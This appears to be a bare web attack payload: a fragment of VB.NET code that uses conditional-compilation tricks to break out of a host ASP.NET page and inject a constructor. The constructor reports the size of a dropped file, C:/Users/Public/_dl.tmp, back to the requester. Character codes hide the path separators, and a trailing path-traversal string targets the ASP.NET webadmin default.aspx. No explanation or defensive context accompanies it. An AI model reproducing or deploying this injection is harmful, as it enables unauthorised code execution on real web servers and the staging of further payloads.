:",1)
#If P=0
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Users"&Chr(47)&"Public"&Chr(47)&"_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'9d9871dc/.../.../.../.../.../.../.../.../Windows/WinSxS/arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..